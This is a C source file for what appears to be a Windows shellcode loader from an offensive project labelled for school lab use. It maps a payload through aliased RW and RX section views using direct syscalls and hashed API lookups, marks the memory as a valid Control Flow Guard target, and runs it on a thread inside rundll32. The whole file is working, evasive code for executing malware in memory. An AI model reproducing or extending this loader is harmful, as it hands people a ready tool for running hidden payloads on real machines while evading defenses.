/*
 * section_map.c - technique: NtCreateSection + dual NtMapViewOfSection.
 * Section protection PAGE_EXECUTE_READ; one RW view receives the payload,
 * the aliasing RX view executes it - never a third PAGE_EXECUTE_READWRITE
 * mapping. Generated project; authorized school lab use ONLY.
 */
#include <windows.h>
#include "runtime.h"
#include "config.h"
#include "hashes.h"
#include "syscalls.h"

/* CFG-safe thread entry: starts in this image (a valid call target);
   the payload itself is invoked via an indirect call from this
   non-CFG-instrumented module, which Windows does not validate. */
static DWORD WINAPI wf_payload_stub(LPVOID p) {
    ((void (WINAPI*)(void))p)();
    return 0;
}

#if DEBUG_OUT
/* last-chance crash reporter: the OS calls this before terminating the
   process after an unhandled exception (payload threads have no SEH frames),
   so any payload crash still produces a box with code, address, progress */
static volatile DWORD g_slot[2] = {0, 0};
void wf_log_append(const char* s);
/* debug wrapper: static imports only — no hash resolution in the debug
   path, so instrumentation cannot crash. Payload runs on a nested thread;
   progress slot shows its last checkpoint. */
static DWORD WINAPI wf_dbg_start(LPVOID p) {
    unsigned char* q = (unsigned char*)p;
    char m[64];
    unsigned i;
    DWORD xc = 0;
    HANDLE ht;
    /* ctx passed to the payload: {logf, slot} — payload file-logs each stage */
    void* ctx[2];
    extern void wf_log_append(const char*);
    ctx[0] = (void*)wf_log_append;
    ctx[1] = (void*)g_slot;
    extern char wf_g_log[];
    (void)wf_g_log;
    {
        DWORD lo0 = (DWORD)(unsigned long long)ctx[0], hi0 = (DWORD)((unsigned long long)ctx[0] >> 32);
        DWORD lo1 = (DWORD)(unsigned long long)ctx[1], hi1 = (DWORD)((unsigned long long)ctx[1] >> 32);
        wsprintfA(m, "ctx0=%08X%08X ctx1=%08X%08X;", hi0, lo0, hi1, lo1);
        wf_log_append(m);
    }
    wf_log_append("thr enter bytes=");
    for (i = 0; i < 8; i++) {
        unsigned b = q[i];
        char h[3];
        h[0] = (b >> 4) < 10 ? '0' + (b >> 4) : 'A' + (b >> 4) - 10;
        h[1] = (b & 15) < 10 ? '0' + (b & 15) : 'A' + (b & 15) - 10;
        h[2] = 0;
        wf_log_append(h);
    }
    wf_log_append(";");
    /* run the payload INLINE on this (non-CFG-instrumented) thread:
       a separate CreateThread into anonymous memory gets its start address
       CFG-validated by Windows and fast-fails before any payload code runs */
    wf_log_append("pl call;");
    xc = (DWORD)((unsigned long long (*)(void*))p)((void*)ctx);
    wsprintfA(m, "thr done exit=%08lX;", (unsigned long)xc);
    wf_log_append(m);
    return 0;
}
#endif

BOOL wf_exec(const BYTE* buf, DWORD len, void** rxBase, DWORD* rxLen) {
    typedef void* (WINAPI* fn_gcp_t)(void);
    typedef HANDLE (WINAPI* fn_ct_t)(void*, DWORD, void* (*)(void*), void*, DWORD, DWORD*);
    fn_gcp_t gcp;
    fn_ct_t ct;
    LARGE_INTEGER maxsize;
    HANDLE hsec = NULL;
    void *rwview = NULL, *rxview = NULL;
    SIZE_T rwsize, rxsize;
    NTSTATUS s;

    *rxBase = NULL;
    *rxLen = 0;
    if (len == 0) return FALSE;

    gcp = (fn_gcp_t)wf_kfunc(HASH_GETCURRENTPROCESS);
    ct = (fn_ct_t)wf_kfunc(HASH_CREATETHREAD);
    if (gcp == NULL || ct == NULL) {
#if DEBUG_OUT
        MessageBoxA(NULL, "sec: kfunc NULL (gcp/ct)", "wf-sec", 0);
#endif
        return FALSE;
    }

    maxsize.QuadPart = (LONG)len;
#if DEBUG_OUT
    wf_log_append("sec:create;\r\n");
#endif
    s = wf_Nx_NtCreateSection(&hsec,
                              SECTION_MAP_READ | SECTION_MAP_WRITE | SECTION_MAP_EXECUTE,
                              NULL, &maxsize, PAGE_EXECUTE_READWRITE /* section ceiling; views
                                 * below are RW and RX - no mapping is
                                 * ever RWX */, SEC_COMMIT, NULL);
    if (s != 0 || hsec == NULL) {
#if DEBUG_OUT
        { char m[80]; wsprintfA(m, "sec: NtCreateSection s=%08lX h=%p", (unsigned long)s, (void*)hsec); MessageBoxA(NULL, m, "wf-sec", 0); }
#endif
        return FALSE;
    }

    rwsize = (SIZE_T)len;
#if DEBUG_OUT
    wf_log_append("sec:map rw;\r\n");
#endif
    s = wf_Nx_NtMapViewOfSection(hsec, gcp(), &rwview, 0, 0, NULL, &rwsize,
                                 1 /* ViewShare */, 0, PAGE_READWRITE);
    if (s != 0 || rwview == NULL) {
#if DEBUG_OUT
        { char m[80]; wsprintfA(m, "sec: MapView rw s=%08lX p=%p", (unsigned long)s, rwview); MessageBoxA(NULL, m, "wf-sec", 0); }
#endif
        return FALSE;
    }

    rxsize = (SIZE_T)len;
#if DEBUG_OUT
    wf_log_append("sec:map rx;\r\n");
#endif
    s = wf_Nx_NtMapViewOfSection(hsec, gcp(), &rxview, 0, 0, NULL, &rxsize,
                                 1 /* ViewShare */, 0, PAGE_EXECUTE_READ);
    if (s != 0 || rxview == NULL) {
#if DEBUG_OUT
        { char m[80]; wsprintfA(m, "sec: MapView rx s=%08lX p=%p", (unsigned long)s, rxview); MessageBoxA(NULL, m, "wf-sec", 0); }
#endif
        wf_Nx_NtUnmapViewOfSection(gcp(), rwview);
        return FALSE;
    }

    /* both views alias the same pages: write through the RW view
       (the RX view is PAGE_EXECUTE_READ - writing to it faults) */
#if DEBUG_OUT
    wf_log_append("sec:copy;\r\n");
#endif
    wf_copy(rwview, buf, (unsigned long)len);
    *rxBase = rxview;
    *rxLen = len;

    /* CFG: mark the payload entry as a valid indirect-call target. On
       CFG-enabled processes (rundll32 is), CreateThread/indirect calls into
       anonymous memory fast-fail - no exception, silent process death. */
    {
        typedef BOOL (WINAPI* fn_spvct_t)(HANDLE, void*, SIZE_T, ULONG, ULONG*);
        fn_spvct_t spvct = (fn_spvct_t)(void*)wf_kfunc(HASH_SETPROCESSVALIDCALLTARGETS);
        if (spvct == NULL) {
            /* recent Win11 builds export CFG APIs from KERNELBASE only */
            HMODULE kbase = wf_find_module(HASH_M_KERNELBASE_DLL);
            if (kbase != NULL) spvct = (fn_spvct_t)(void*)wf_find_func(kbase, HASH_SETPROCESSVALIDCALLTARGETS);
        }
#if DEBUG_OUT
        if (spvct == NULL) wf_log_append("cfg=unavailable;\r\n");
#endif
        if (spvct != NULL) {
            ULONG info[2] = { 0, 1 }; /* {Offset=entry, Flags=CFG_CALL_TARGET_VALID} */
            BOOL ok = spvct(gcp(), rxview, (SIZE_T)len, 1, info);
#if DEBUG_OUT
            wf_log_append(ok ? "cfg=applied;\r\n" : "cfg=rejected;\r\n");
#endif
        }
    }

    {
        typedef HANDLE (WINAPI* fn_wso_t)(void*, DWORD);
        fn_wso_t wso = (fn_wso_t)wf_kfunc(HASH_WAITFORSINGLEOBJECT);
                HANDLE ht = ct(NULL, 0, (void* (*)(void*))wf_payload_stub, (void*)rxview, 0, NULL);
        if (ht == NULL) {
#if DEBUG_OUT
            MessageBoxA(NULL, "sec: CreateThread NULL", "wf-sec", 0);
#endif
            return FALSE;
        }
        /* always wait: returning early lets the host FreeLibrary unload this
           module under the running payload thread (silent builds lost calc
           to exactly that race; debug only survived because it waited) */
        if (wso != NULL) wso(ht, 0xFFFFFFFF /* INFINITE */);
#if DEBUG_OUT
        wf_log_append("sec:thread started;\r\n");
        wf_log_append("sec:wait done;\r\n");
#endif
        CloseHandle(ht);
    }
    return TRUE;
}
